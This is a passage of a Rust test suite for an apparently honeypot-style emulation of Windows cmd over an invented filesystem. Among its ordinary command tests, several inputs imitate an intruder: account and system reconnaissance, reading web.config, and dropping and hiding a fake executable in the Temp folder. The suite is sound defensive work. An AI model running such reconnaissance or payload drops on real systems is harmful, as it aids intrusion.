//! The Windows `cmd` flavour over an invented filesystem and the illustrative dialect. The
//! texts come from the fixture; what is tested is the interpreter's mechanisms.

mod common;

use std::sync::{Arc, Mutex};

use base64::Engine as _;

use common::*;
use rsh_base::BoxFuture;
use rsh_clishell::cmd::{CmdDialect, CmdPersona, CompiledCmd};
use rsh_clishell::event::{CollectingObserver, ShellEvent};
use rsh_clishell::hooks::{FetchHook, FetchOutcome, FetchRequest};
use rsh_clishell::shell::{FsSpec, MemFs};
use rsh_clishell::{Limits, SessionOptions, ShellSession};

fn dialect() -> Arc<CompiledCmd> {
    let d = CmdDialect::from_yaml(&fixture("illustrative-cmd.yaml")).expect("parse cmd");
    d.compile(Limits::default().template_fuel)
        .expect("compile cmd")
}

fn windows_fs() -> MemFs {
    let spec: FsSpec =
        serde_yaml_ng::from_str(&fixture("illustrative-windows-fs.yaml")).expect("fs spec");
    MemFs::from_spec(&spec, 64 << 20, 100_000).expect("fs")
}

fn persona() -> CmdPersona {
    CmdPersona {
        facts: serde_json::json!({
            "hostname": "web01",
            "domain": "CORP",
            "tz_offset": 0,
            "tz_name": "UTC",
            "volume_label": "System",
            "volume_serial": "1A2B-3C4D",
            "free_bytes": "12,345,678",
            "os_name": "Illustrative Windows",
            "os_version": "0.0.1",
            "users": [
                {"name": "Administrator", "full_name": "", "active": true,
                 "groups": ["Administrators"]},
                {"name": "websvc", "full_name": "Web Service", "active": true,
                 "groups": ["Users"]}
            ],
            "processes": [
                {"name": "System", "pid": 4, "session": "Services", "mem_kb": 140}
            ],
            "interfaces": [
                {"name": "Ethernet0", "ipv4": "10.0.0.5", "mask": "255.255.255.0",
                 "gateway": "10.0.0.1"}
            ]
        }),
        user: "websvc".into(),
        cwd: r"C:\inetpub\wwwroot".into(),
        uid: 1000,
        gid: 1000,
    }
}

/// A line-mode session (one command line per `exec`) over a fresh filesystem.
struct Cmd {
    s: ShellSession,
    obs: Arc<CollectingObserver>,
}

impl Cmd {
    fn new() -> Self {
        Self::with_limits(Limits::default())
    }

    fn with_limits(limits: Limits) -> Self {
        let (hooks, obs) = hooks();
        let mut p = params(hooks);
        p.limits = limits;
        let s = ShellSession::cmd(dialect(), persona(), Box::new(windows_fs()), p, line_mode())
            .expect("cmd session");
        Self { s, obs }
    }

    /// Runs one line; returns the output with `\r\n` shown as `\n`, and the status.
    async fn run(&mut self, line: &str) -> (String, i32) {
        let r = self.s.exec(line.as_bytes()).await;
        let all: Vec<u8> = r.chunks.iter().flat_map(|c| c.bytes.clone()).collect();
        (show(&all).replace("\r\n", "\n"), r.exit_status)
    }

    async fn out(&mut self, line: &str) -> String {
        self.run(line).await.0
    }

    /// Checks a list of (line, expected output) pairs run in order.
    async fn check(&mut self, cases: &[(&str, &str)]) {
        let mut bad = Vec::new();
        for (line, want) in cases {
            let got = self.out(line).await;
            if got != *want {
                bad.push(format!("{line:?}\n   want {want:?}\n   got  {got:?}"));
            }
        }
        assert!(bad.is_empty(), "\n{}", bad.join("\n"));
    }
}

#[tokio::test]
async fn expansion_quoting_and_escapes() {
    let mut c = Cmd::new();
    c.check(&[
        ("echo hello world", "hello world\n"),
        ("echo.", "\n"),
        ("echo(on", "on\n"),
        ("echo", "ECHO is on.\n"),
        ("echo %USERNAME%@%computername%", "websvc@WEB01\n"),
        ("echo %nothing% 100% %", "%nothing% 100% %\n"),
        (
            "echo %USERNAME:~0,3% %USERNAME:~-3% %USERNAME:~1,-1%",
            "web svc ebsv\n",
        ),
        ("echo %USERNAME:web=net% %USERNAME:*web=x%", "netsvc xsvc\n"),
        (r#"echo "a & b | c""#, "\"a & b | c\"\n"),
        ("echo a^&b ^| c ^^ d", "a&b | c ^ d\n"),
        ("echo ^%PATH^%", "%PATH%\n"),
        ("set X=1&echo %X%", "%X%\n"),
        ("echo %X%", "1\n"),
        ("echo !X!", "!X!\n"),
        (r#"cmd /v:on /c "set Y=2&echo !Y!""#, "2\n"),
        (r#"set "Z=quoted value" trailing"#, ""),
        ("echo [%Z%]", "[quoted value]\n"),
        ("set Z=", ""),
        ("echo [%Z%]", "[%Z%]\n"),
        ("echo %CD%", "C:\\inetpub\\wwwroot\n"),
        ("@echo quiet", "quiet\n"),
        ("rem echo no & echo no", ""),
    ])
    .await;
}

#[tokio::test]
async fn operators_pipes_and_groups() {
    let mut c = Cmd::new();
    c.check(&[
        ("echo a & echo b", "a \nb\n"),
        ("echo a && echo b", "a \nb\n"),
        ("echo a || echo b", "a \n"),
        ("nosuch 2>nul && echo yes || echo no", "no\n"),
        ("(echo a & echo b) | findstr b", "b\n"),
        ("echo one two| findstr two", "one two\n"),
        (r"type C:\Data\notes.txt | findstr /i gamma", "Gamma 3\n"),
        ("echo a|findstr a|findstr a", "a\n"),
        // Each side of a pipe runs in its own command processor.
        ("set P=outer", ""),
        ("set P=inner | echo x", "x\n"),
        ("echo %P%", "outer\n"),
        (r"cd C:\Data | echo x", "x\n"),
        ("cd", "C:\\inetpub\\wwwroot\n"),
        ("exit | echo still here", "still here\n"),
        ("echo alive", "alive\n"),
    ])
    .await;
}

#[tokio::test]
async fn redirections() {
    let mut c = Cmd::new();
    c.check(&[
        (r"cd C:\Data", ""),
        ("echo first>out.txt", ""),
        ("echo second >> out.txt", ""),
        ("type out.txt", "first\nsecond \n"),
        ("echo hi 1>&2", "hi \n"),
        ("nosuch 2>nul", ""),
        ("nosuch >err.txt 2>&1", ""),
        (
            "type err.txt",
            "'nosuch' is not recognized as a command here (illustrative).\n",
        ),
        ("(echo g1 & echo g2) > g.txt", ""),
        ("type g.txt", "g1 \ng2\n"),
        ("findstr beta < notes.txt", "beta 2\n"),
        (
            "findstr beta < missing.txt",
            "The system cannot find the file specified.\n",
        ),
        ("echo x > nul", ""),
        ("echo x > con", "x \n"),
        // The target is opened before the command runs.
        ("echo keep> k.txt", ""),
        (
            r"del k.txt > C:\nowhere\log.txt",
            "The system cannot find the path specified.\n",
        ),
        ("type k.txt", "keep\n"),
        ("type k.txt > k.txt", ""),
        ("type k.txt", ""),
        (">empty.txt", ""),
        ("echo a>>empty.txt>nul", ""),
        ("type empty.txt", ""),
        ("echo a>two.txt 2>two.txt", ""),
        ("type two.txt", "a \n"),
    ])
    .await;
    // The new file is listed, empty, by the command writing into it.
    let listing = c.out("dir /b > listing.txt & type listing.txt").await;
    assert!(listing.contains("listing.txt"), "{listing:?}");
}

#[tokio::test]
async fn directories_drives_and_listing() {
    let mut c = Cmd::new();
    c.check(&[
        ("cd", "C:\\inetpub\\wwwroot\n"),
        ("cd..", ""),
        ("cd", "C:\\inetpub\n"),
        (r"cd\", ""),
        ("cd", "C:\\\n"),
        (r#"cd "program files""#, ""),
        ("cd", "C:\\Program Files\n"),
        (r"cd /d c:\DATA", ""),
        ("echo %cd%", "C:\\Data\n"),
        ("chdir /windows/system32", ""),
        ("cd", "C:\\Windows\\system32\n"),
        ("c:", ""),
        ("d:", "The system cannot find the drive specified.\n"),
        (r"cd D:\x", "The system cannot find the drive specified.\n"),
        (
            r"cd C:\nosuch",
            "The system cannot find the path specified.\n",
        ),
        (r"cd C:\Data\notes.txt", "The directory name is invalid.\n"),
        (r"cd /d C:\Data", ""),
        ("dir /b", "notes.txt\nservers.csv\n"),
        ("dir /b *.csv", "servers.csv\n"),
        ("dir /b nosuch", "File Not Found\n"),
    ])
    .await;
    let (long, status) = c.run("dir").await;
    assert_eq!(status, 0);
    for want in [
        " Volume in drive C is System",
        " Directory of C:\\Data\n",
        "notes.txt",
        "2 File(s)",
        "bytes free",
    ] {
        assert!(long.contains(want), "{want:?} in {long}");
    }
    let tree = c.out(r"dir /s /b C:\inetpub").await;
    assert_eq!(
        tree,
        "C:\\inetpub\\wwwroot\nC:\\inetpub\\wwwroot\\images\nC:\\inetpub\\wwwroot\\index.html\n\
         C:\\inetpub\\wwwroot\\web.config\nC:\\inetpub\\wwwroot\\images\\logo.png\n"
    );
}

#[tokio::test]
async fn file_commands() {
    let mut c = Cmd::new();
    c.check(&[
        (r"cd C:\Data", ""),
        ("mkdir a\\b\\c", ""),
        ("md a", "A subdirectory or file a already exists.\n"),
        ("copy notes.txt a\\b\\c", "        1 file(s) copied.\n"),
        ("type A\\B\\C\\NOTES.TXT", "alpha 1\nbeta 2\nGamma 3\n"),
        (
            "copy notes.txt notes.txt",
            "The file cannot be copied onto itself.\n",
        ),
        (
            "copy notes.txt NOTES.TXT",
            "The file cannot be copied onto itself.\n",
        ),
        (
            "copy nosuch x",
            "The system cannot find the file specified.\n",
        ),
        ("copy *.csv copy.txt", "        1 file(s) copied.\n"),
        ("del copy.txt", ""),
        ("del copy.txt", "Could Not Find C:\\Data\\copy.txt\n"),
        ("del /q a\\b\\c", ""),
        ("dir /b a\\b\\c", "File Not Found\n"),
        (
            "more servers.csv",
            "# comment\nweb01,10.0.0.5,web\nsql01,10.0.0.9,db\n",
        ),
        (r#"findstr /n /c:"beta 2" notes.txt"#, "2:beta 2\n"),
        ("findstr /v /i ALPHA notes.txt", "beta 2\nGamma 3\n"),
        ("findstr /r \"^.eta\" notes.txt", "beta 2\n"),
        ("findstr zzz notes.txt", ""),
        (r"where whoami", "C:\\Windows\\system32\\whoami.exe\n"),
        (
            "where zzz",
            "INFO: Could not find files for the given pattern(s).\n",
        ),
    ])
    .await;
    assert_eq!(c.run("findstr zzz notes.txt").await.1, 1);
    // Deleting a directory's files asks first.
    let r = c.out("del a").await;
    assert!(r.contains("Are you sure (Y/N)?"), "{r:?}");
}

#[tokio::test]
async fn if_and_for() {
    let mut c = Cmd::new();
    c.check(&[
        (r"cd C:\Data", ""),
        ("if exist notes.txt echo there", "there\n"),
        ("if not exist nosuch echo absent", "absent\n"),
        ("if exist nosuch (echo a) else (echo b)", "b\n"),
        ("if 1==2 echo a else echo b", ""),
        ("if /i AbC==abc echo same", "same\n"),
        ("if not AbC==abc echo differ", "differ\n"),
        (r#"if "%NOPE%"=="" echo empty"#, ""),
        ("if 10 gtr 9 echo numeric", "numeric\n"),
        (r#"if "10" lss "9" echo text"#, "text\n"),
        ("if defined USERNAME echo yes", "yes\n"),
        ("nosuch 2>nul & if errorlevel 9009 echo nine", "nine\n"),
        ("for %i in (a b c) do @echo %i", "a\nb\nc\n"),
        ("for %i in (*.txt) do @echo %i", "notes.txt\n"),
        (
            r"for /d %i in (C:\inetpub\*) do @echo %i",
            "C:\\inetpub\\wwwroot\n",
        ),
        ("for /l %i in (1,2,5) do @echo %i", "1\n3\n5\n"),
        ("for /l %i in (3,-1,1) do @echo %i", "3\n2\n1\n"),
        (
            r#"for /f %i in (notes.txt) do @echo %i"#,
            "alpha\nbeta\nGamma\n",
        ),
        (
            r#"for /f "tokens=1,2 delims=," %a in (servers.csv) do @echo %a=%b"#,
            "# comment=%b\nweb01=10.0.0.5\nsql01=10.0.0.9\n",
        ),
        (
            r#"for /f %i in ('whoami') do @echo [%i]"#,
            "[corp\\websvc]\n",
        ),
        (
            r#"for /f "tokens=1* delims= " %a in ("k v w") do @echo %b-%a"#,
            "v w-k\n",
        ),
        (r#"for /f "usebackq" %i in (`hostname`) do @set H=%i"#, ""),
        ("echo %H%", "web01\n"),
        (
            "for %i in (1 2) do @for %j in (x y) do @echo %i%j",
            "1x\n1y\n2x\n2y\n",
        ),
    ])
    .await;
}

#[tokio::test]
async fn arithmetic_prompt_and_exit_statuses() {
    let mut c = Cmd::new();
    c.check(&[
        ("set /a 2+3*4", "14"),
        ("set /a (1+2)*3", "9"),
        ("set /a x=10, y=x*3", "30"),
        ("echo %x% %y%", "10 30\n"),
        ("set /a x+=5", "15"),
        ("set /a 7%3", "1"),
        (r#"set /a "1<<4""#, "16"),
        ("set /a 0x10+010", "24"),
        ("set /a -7/2", "-3"),
        ("set /a 1/0", "Divide by zero error.\n"),
        ("set /a 1+", "Missing operand.\n"),
        ("set /a (1", "Unbalanced parenthesis.\n"),
        (
            "set nothing_defined",
            "Environment variable nothing_defined not defined\n",
        ),
    ])
    .await;
    assert_eq!(c.run("cmd /c exit 5").await.1, 5);
    c.check(&[
        (r#"cmd /c "exit 7""#, ""),
        ("echo %errorlevel%", "7\n"),
        (r#"cmd /c "@echo off""#, ""),
        ("echo", "ECHO is on.\n"),
        (r#"cmd /c "set INNER=1""#, ""),
        ("set INNER", "Environment variable INNER not defined\n"),
    ])
    .await;
}

#[tokio::test]
async fn set_p_reads_what_is_typed() {
    let (hooks, _obs) = hooks();
    let mut s = ShellSession::cmd(
        dialect(),
        persona(),
        Box::new(windows_fs()),
        params(hooks),
        pty(),
    )
    .expect("cmd session");
    let (out, _) = drive(&mut s, b"set /p A=Name: \rbob\recho got %A%\rexit\r").await;
    let out = show(&out);
    assert!(out.contains("Name: "), "{out}");
    assert!(out.contains("got bob"), "{out}");
}

async fn typed(input: &[u8]) -> (String, Arc<CollectingObserver>) {
    let (hooks, obs) = hooks();
    let mut s = ShellSession::cmd(
        dialect(),
        persona(),
        Box::new(windows_fs()),
        params(hooks),
        pty(),
    )
    .expect("cmd session");
    let (out, _) = drive(&mut s, input).await;
    (show(&out), obs)
}

#[tokio::test]
async fn output_precedes_later_prompts() {
    let (t, _) = typed(b"echo first& set /p A=Name: \rbob\rexit\r").await;
    let (first, name) = (t.rfind("first\r\n"), t.rfind("Name: "));
    assert!(first.is_some() && first < name, "{t:?}");
    let (t, obs) = typed(b"mkdir d& echo x>d\\f\recho one& del d\rn\recho two\rexit\r").await;
    let (one, ask) = (t.rfind("one\r\n"), t.find("Are you sure"));
    assert!(one.is_some() && one < ask, "{t:?}");
    assert!(t.contains("\r\ntwo\r\n"), "{t:?}");
    assert!(
        !obs.events()
            .iter()
            .any(|e| matches!(e, ShellEvent::FileDeleted { .. })),
        "{t:?}"
    );
}

#[tokio::test]
async fn prompts_without_input_stay_in_the_answer() {
    let mut c = Cmd::new();
    c.run(r"mkdir C:\Data\d & echo x>C:\Data\d\f").await;
    let out = c.out(r"del C:\Data\d").await;
    assert_eq!(out, "C:\\Data\\d\\*, Are you sure (Y/N)? ");
    assert_eq!(c.out(r"dir /b C:\Data\d").await, "f\n");
    assert_eq!(c.run("set /p A=Who? ").await, ("Who? ".to_owned(), 1));
}

#[tokio::test]
async fn the_interrupt_key_stops_the_line() {
    let (t, obs) = typed(b"ping 127.0.0.1 & echo after>done.txt\r\x03").await;
    assert!(t.contains("^C"), "{t:?}");
    let events = obs.events();
    assert!(
        events
            .iter()
            .any(|e| matches!(e, ShellEvent::Signal { .. }))
    );
    assert!(
        !events
            .iter()
            .any(|e| matches!(e, ShellEvent::FileWritten { .. })),
        "{t:?}"
    );
    // Without the key the rest of the line runs.
    let (t, obs) = typed(b"ping 127.0.0.1 & echo after>done.txt\rexit\r").await;
    assert!(t.contains("Pinging 127.0.0.1"), "{t:?}");
    assert!(
        obs.events()
            .iter()
            .any(|e| matches!(e, ShellEvent::FileWritten { .. }))
    );
}

#[tokio::test]
async fn variables_are_bounded_together() {
    let mut c = Cmd::with_limits(Limits {
        max_variable_bytes: 4096,
        max_variable_memory: 16 * 1024,
        ..Limits::default()
    });
    c.run(&format!("set A0={}", "a".repeat(1000))).await;
    for i in 1..40 {
        c.run(&format!("set A{i}=%A{}%", i - 1)).await;
    }
    let all = c.out("set").await;
    assert!(all.len() < 17 * 1024, "{}", all.len());
    assert!(
        c.obs
            .events()
            .iter()
            .any(|e| matches!(e, ShellEvent::Anomaly { kind, .. } if kind == "variable_limit"))
    );
}

#[tokio::test]
async fn identity_misses_and_events() {
    let mut c = Cmd::new();
    c.check(&[
        ("whoami", "corp\\websvc\n"),
        (r"C:\Windows\System32\whoami.exe", "corp\\websvc\n"),
        ("hostname", "web01\n"),
    ])
    .await;
    assert!(c.out("net user").await.contains("Administrator"));
    assert!(c.out("net user websvc").await.contains("Web Service"));
    assert_eq!(c.run("net user nobody").await.1, 2);
    assert!(c.out("ipconfig").await.contains("10.0.0.5"));
    assert!(c.out("systeminfo").await.contains("WEB01"));
    assert!(c.out("tasklist").await.contains("System"));
    assert!(c.out("ver").await.contains("0.0.1"));
    assert_eq!(c.run("ping -n 1 example.invalid").await.1, 1);
    assert_eq!(c.run("frobnicate").await.1, 9009);
    c.run(r"type C:\inetpub\wwwroot\web.config").await;
    c.run("echo x>new.txt & del new.txt").await;
    let events = c.obs.events();
    let has = |f: &dyn Fn(&ShellEvent) -> bool| events.iter().any(f);
    assert!(has(
        &|e| matches!(e, ShellEvent::FileRead { path, .. } if path.ends_with("web.config"))
    ));
    assert!(has(
        &|e| matches!(e, ShellEvent::FileWritten { path, .. } if path.ends_with("new.txt"))
    ));
    assert!(has(
        &|e| matches!(e, ShellEvent::FileDeleted { path } if path.ends_with("new.txt"))
    ));
}

#[tokio::test]
async fn work_is_bounded() {
    let mut c = Cmd::with_limits(Limits {
        max_output_bytes: 4096,
        max_script_commands: 200,
        ..Limits::default()
    });
    let out = c.out("for /l %i in (1,0,1) do @echo %i").await;
    assert!(out.len() <= 4096 + 64, "{}", out.len());
    let out = c.out("for /l %i in (1,1,2000000000) do @echo y").await;
    assert!(out.len() <= 4096 + 64, "{}", out.len());
    // Deeply nested input neither overflows the stack nor runs away.
    for line in [
        format!("{}echo x{}", "(".repeat(400), ")".repeat(400)),
        format!("{}echo x", "if 1==1 ".repeat(400)),
        format!("{}echo x", "for %i in (a) do ".repeat(200)),
        format!("{}echo x", "cmd /c ".repeat(200)),
        format!("set /a {}1{}", "(".repeat(500), ")".repeat(500)),
        format!("set /a {}1", "-".repeat(500)),
        format!("set /a {}1", "a=".repeat(500)),
    ] {
        c.run(&line).await;
    }
    // Nesting at the parser's limit still runs.
    let line = format!("{}echo deep{}", "(".repeat(30), ")".repeat(30));
    assert_eq!(c.out(&line).await, "deep\n");
    // A file that doubles itself stays within the file and output limits.
    c.run("echo 0123456789>C:\\Data\\big").await;
    for _ in 0..30 {
        c.run("type C:\\Data\\big >> C:\\Data\\big & type C:\\Data\\big >nul")
            .await;
    }
    assert!(c.out("echo end").await.contains("end"));
}

#[test]
fn the_persona_directory_must_exist() {
    let (hooks, _) = hooks();
    let mut p = persona();
    p.cwd = r"C:\nosuch".into();
    let r = ShellSession::cmd(
        dialect(),
        p,
        Box::new(windows_fs()),
        params(hooks),
        SessionOptions {
            pty: None,
            skip_delays: true,
            window: None,
        },
    );
    assert!(r.is_err());
}

impl Cmd {
    /// Writes `lines` as a batch file at `path`.
    async fn batch(&mut self, path: &str, lines: &[&str]) {
        for (i, line) in lines.iter().enumerate() {
            // Typed lines: quote what the writing line itself would act on.
            let mut safe = String::new();
            let mut quoted = false;
            for c in line.chars() {
                if c == '"' {
                    quoted = !quoted;
                }
                if !quoted && "&|<>()^%".contains(c) {
                    safe.push('^');
                }
                safe.push(c);
            }
            let op = if i == 0 { ">" } else { ">>" };
            let (out, _) = self.run(&format!("{op}\"{path}\" echo({safe}")).await;
            assert_eq!(out, "", "writing {line:?}");
        }
    }

    fn execs(&self) -> Vec<(String, String, String)> {
        self.obs
            .events()
            .iter()
            .filter_map(|e| match e {
                ShellEvent::ExecutionAttempt {
                    path,
                    kind,
                    outcome,
                    ..
                } => Some((path.clone(), kind.clone(), outcome.clone())),
                _ => None,
            })
            .collect()
    }
}

#[tokio::test]
async fn batch_files_run_line_by_line() {
    let mut c = Cmd::new();
    c.run(r"cd C:\Data").await;
    c.batch(
        "t.bat",
        &[
            "@echo off",
            "set N=0",
            ":again",
            "set /a N+=1",
            "echo pass %N% of %1",
            "if %N% lss 3 goto again",
            "if \"%~2\"==\"two words\" (",
            "  echo second is %2",
            "  echo and unquoted %~2",
            ") else (",
            "  echo no second",
            ")",
            "call :sub x y",
            "echo back %errorlevel%",
            "for %%i in (notes.txt servers.csv) do echo %%~ni %%~xi %%~zi",
            "echo [%undefined%] 100%% %",
            "goto :eof",
            "echo not reached",
            ":sub",
            "echo in %0 with %1 %2 all=%*",
            "shift",
            "echo then %1",
            "exit /b 4",
        ],
    )
    .await;
    c.check(&[(
        "t.bat first \"two words\"",
        "pass 1 of first\npass 2 of first\npass 3 of first\nsecond is \"two words\"\n\
         and unquoted two words\nin :sub with x y all=x y\nthen y\nback 4\n\
         notes .txt 26\nservers .csv 50\n[] 100% \n",
    )])
    .await;
    // The echo setting is the command line's again, and nothing set stays unless the file
    // left it.
    c.check(&[("echo", "ECHO is on.\n"), ("echo %N%", "3\n")])
        .await;
    assert_eq!(
        c.execs(),
        [(
            "/c/Data/t.bat".to_owned(),
            "batch".to_owned(),
            "interpreted".to_owned()
        )]
    );
}

#[tokio::test]
async fn batch_lines_are_echoed_until_echo_off() {
    let mut c = Cmd::new();
    c.run(r"cd C:\Data").await;
    c.batch("e.cmd", &["echo one", "@echo two"]).await;
    c.check(&[("e", "\nC:\\Data>echo one\none\ntwo\n")]).await;
}

#[tokio::test]
async fn calls_transfers_and_setlocal() {
    let mut c = Cmd::new();
    c.run(r"cd C:\Data").await;
    c.batch(
        "outer.bat",
        &[
            "@echo off",
            "set KEEP=outer",
            "setlocal enabledelayedexpansion",
            "set KEEP=inner",
            "echo !KEEP!",
            "endlocal",
            "echo %KEEP%",
            "call inner.bat from-outer",
            "echo after call, %FROM%",
            "inner.bat from-transfer",
            "echo never",
        ],
    )
    .await;
    c.batch(
        "inner.bat",
        &["set FROM=%1", "echo inner %~nx0 %1", "echo dir %~dp0"],
    )
    .await;
    c.check(&[(
        "call outer.bat",
        "inner\nouter\ninner inner.bat from-outer\ndir C:\\Data\\\nafter call, from-outer\n\
         inner inner.bat from-transfer\ndir C:\\Data\\\n",
    )])
    .await;
    c.check(&[
        ("goto nowhere", ""),
        (
            "call :nowhere",
            "Invalid attempt to call batch label outside of batch script.\n",
        ),
        ("set A=^%USERNAME^%", ""),
        ("call echo %A%", "websvc\n"),
        (r#"cmd /c "inner.bat x""#, "\nC:\\Data>set FROM=x\n\nC:\\Data>echo inner inner.bat x\ninner inner.bat x\n\nC:\\Data>echo dir C:\\Data\\\ndir C:\\Data\\\n"),
        ("echo %FROM%", "from-transfer\n"),
    ])
    .await;
    c.batch(
        "bad.bat",
        &["@echo off", "echo a", "goto missing", "echo b"],
    )
    .await;
    c.check(&[(
        "bad",
        "a\nThe system cannot find the batch label specified - missing\n",
    )])
    .await;
}

#[tokio::test]
async fn runaway_batch_files_are_cut() {
    let mut c = Cmd::with_limits(Limits {
        max_output_bytes: 8192,
        max_script_commands: 500,
        ..Limits::default()
    });
    c.run(r"cd C:\Data").await;
    let files: &[(&str, &[&str])] = &[
        ("loop.bat", &[":a", "goto a"]),
        ("comments.bat", &[":a", "::x", "::y", "goto a"]),
        ("self.bat", &["call self.bat"]),
        ("tail.bat", &["tail.bat"]),
        ("label.bat", &[":a", "call :a"]),
        ("deep.bat", &[":a", "((((((((((((((call :a))))))))))))))"]),
        ("child.bat", &["cmd /c child.bat"]),
        (
            "mixed.bat",
            &[":a", "for %%i in (1) do (if 1==1 (call :a) else echo)"],
        ),
        ("forf.bat", &["for /f %%i in ('forf.bat') do echo %%i"]),
        ("open.bat", &["if 1==1 (", "echo never closed"]),
        (
            "nest.bat",
            &[
                "set /a D+=1",
                "if %D% lss 31 call nest.bat",
                "cmd /c nest.bat",
            ],
        ),
    ];
    // Deep recursion must fit the stack of an ordinary worker thread.
    for (name, lines) in files {
        c.batch(name, lines).await;
        let (out, _) = c.run(name).await;
        assert!(out.len() <= 16 * 1024, "{name}: {}", out.len());
    }
    assert_eq!(c.out("echo alive").await, "alive\n");
}

#[tokio::test]
async fn running_a_dropped_program_is_reported_not_done() {
    let mut c = Cmd::new();
    c.run(r"cd C:\Windows\Temp").await;
    c.run("echo MZfake>up.exe").await;
    c.run("echo text>broken.exe").await;
    c.run("echo note>readme.txt").await;
    assert_eq!(c.run("up.exe -x 1").await, (String::new(), 0));
    assert_eq!(c.run(r"C:\Windows\Temp\up -y").await, (String::new(), 0));
    assert_eq!(
        c.run("broken").await,
        (
            "This program cannot run here (illustrative).\n".to_owned(),
            216
        )
    );
    assert_eq!(c.run("start /b up.exe").await.1, 0);
    assert_eq!(c.run(r#"start "title" up.exe"#).await.1, 0);
    c.check(&[
        (
            r"C:\Windows\Temp\nothing.exe",
            "'C:\\Windows\\Temp\\nothing.exe' is not recognized as a command here (illustrative).\n",
        ),
        (
            r"C:\nowhere\nothing.exe",
            "The system cannot find the path specified.\n",
        ),
    ])
    .await;
    // A file of the current directory goes before the command of the same name.
    c.check(&[("whoami", "corp\\websvc\n")]).await;
    c.batch("whoami.bat", &["@echo off", "echo not the real one"])
        .await;
    c.check(&[
        ("whoami", "not the real one\n"),
        (r"C:\Windows\System32\whoami.exe", "corp\\websvc\n"),
        (r"cd C:\Data", ""),
        ("whoami", "corp\\websvc\n"),
    ])
    .await;
    let execs = c.execs();
    let up = (
        "/c/Windows/Temp/up.exe".to_owned(),
        "pe".to_owned(),
        "outcome".to_owned(),
    );
    assert_eq!(execs.iter().filter(|e| **e == up).count(), 4, "{execs:?}");
    assert!(
        execs
            .iter()
            .any(|(p, _, o)| p.ends_with("broken.exe") && o == "outcome")
    );
    assert!(
        execs
            .iter()
            .any(|(p, _, o)| p.ends_with("nothing.exe") && o == "not_found")
    );
}

#[tokio::test]
async fn pushd_popd_rename_move_and_rmdir() {
    let mut c = Cmd::new();
    c.check(&[
        (r"cd C:\Data", ""),
        (r"pushd C:\Windows", ""),
        ("cd", "C:\\Windows\n"),
        (r"pushd system32", ""),
        ("pushd", "C:\\Windows\nC:\\Data\n"),
        ("popd", ""),
        ("popd", ""),
        ("cd", "C:\\Data\n"),
        (
            r"pushd C:\nosuch",
            "The system cannot find the path specified.\n",
        ),
        ("popd", ""),
        ("cd", "C:\\Data\n"),
        // ren takes a name, with the old one's parts where the pattern has wildcards.
        ("copy notes.txt a.log >nul", ""),
        ("copy notes.txt b.log >nul", ""),
        ("ren *.log *.old", ""),
        ("dir /b *.old", "a.old\nb.old\n"),
        ("rename a.old A.OLD", ""),
        ("dir /b a.*", "A.OLD\n"),
        (
            "ren A.OLD b.old",
            "A duplicate file name exists, or the file cannot be found.\n",
        ),
        (
            r"ren A.OLD sub\x",
            "The syntax of the command is incorrect.\n",
        ),
        (
            "ren nosuch x",
            "The system cannot find the file specified.\n",
        ),
        ("md in", ""),
        ("move A.OLD in", "        1 file(s) moved.\n"),
        ("move /y b.old in\\A.OLD", "        1 file(s) moved.\n"),
        ("dir /b in", "A.OLD\n"),
        ("move in out", "        1 dir(s) moved.\n"),
        ("dir /b out", "A.OLD\n"),
        (
            "move nosuch out",
            "The system cannot find the file specified.\n",
        ),
        ("rmdir out", "The directory is not empty.\n"),
        ("rd /s /q out", ""),
        ("dir /b out", "File Not Found\n"),
        ("md empty", ""),
        ("rmdir empty", ""),
        ("rmdir notes.txt", "The directory name is invalid.\n"),
        (
            r"rd /s /q C:\Data",
            "The process cannot access the file because it is being used by another process.\n",
        ),
    ])
    .await;
}

#[tokio::test]
async fn hidden_system_and_read_only_files() {
    let mut c = Cmd::new();
    c.check(&[
        (r"cd C:\Data", ""),
        ("dir /b", "notes.txt\nservers.csv\n"),
        ("dir /b /a", "notes.txt\nsecret.ini\nservers.csv\n"),
        ("dir /b /ah", "secret.ini\n"),
        ("dir /b /a-h-d", "notes.txt\nservers.csv\n"),
        ("for %i in (*) do @echo %i", "notes.txt\nservers.csv\n"),
        ("type secret.ini", "k=v\n"),
        ("type *.ini", "The system cannot find the file specified.\n"),
        (
            "copy secret.ini x",
            "The system cannot find the file specified.\n",
        ),
        ("echo y>secret.ini", "Access is denied.\n"),
        ("echo y>>secret.ini", ""),
        ("del secret.ini", "Could Not Find C:\\Data\\secret.ini\n"),
        ("if exist secret.ini echo there", "there\n"),
        ("attrib secret.ini", "   SH      C:\\Data\\secret.ini\n"),
        (
            "attrib +r secret.ini",
            "Not resetting system file - C:\\Data\\secret.ini\n",
        ),
        ("attrib -h -s secret.ini", ""),
        ("dir /b *.ini", "secret.ini\n"),
        ("attrib +r notes.txt", ""),
        ("attrib notes.txt", "A    R     C:\\Data\\notes.txt\n"),
        ("echo x>notes.txt", "Access is denied.\n"),
        ("echo x>>notes.txt", "Access is denied.\n"),
        ("del notes.txt", "Access is denied.\n"),
        ("del /f notes.txt", ""),
        ("dir /b notes.txt", "File Not Found\n"),
        ("attrib +h +s nosuch", "File not found - C:\\Data\\nosuch\n"),
        ("echo MZ>h.exe", ""),
        ("attrib +h +s h.exe", ""),
        ("dir /b h.exe", "File Not Found\n"),
        ("h.exe", ""),
    ])
    .await;
}

#[tokio::test]
async fn xcopy_copies_trees() {
    let mut c = Cmd::new();
    c.check(&[
        (r"cd C:\inetpub", ""),
        (
            r"xcopy wwwroot C:\Windows\Temp\w /s /i /y",
            "wwwroot\\index.html\nwwwroot\\web.config\nwwwroot\\images\\logo.png\n3 File(s) copied\n",
        ),
        (r"dir /b C:\Windows\Temp\w\images", "logo.png\n"),
        (r"xcopy wwwroot\*.config C:\Windows\Temp\c\ /q", "1 File(s) copied\n"),
        (
            r"xcopy nosuch C:\Windows\Temp\n",
            "The system cannot find the file specified.\n",
        ),
        // A tree copied into itself is walked before anything is written.
        (r"xcopy wwwroot wwwroot\copy /e /i /q /y", "3 File(s) copied\n"),
    ])
    .await;
    // Without /i a missing target is asked about; nobody answers here.
    let out = c.out(r"xcopy wwwroot\index.html C:\Windows\Temp\one").await;
    assert!(out.ends_with("(F = file, D = directory)? "), "{out:?}");
    let (t, _) = typed(
        b"xcopy C:\\inetpub\\wwwroot\\index.html C:\\Windows\\Temp\\one\rf\rtype C:\\Windows\\Temp\\one\rexit\r",
    )
    .await;
    assert!(t.contains("Illustrative</body>"), "{t:?}");
}

#[tokio::test]
async fn replacing_a_file_asks_at_the_prompt_but_not_in_batch_files() {
    let (t, _) = typed(
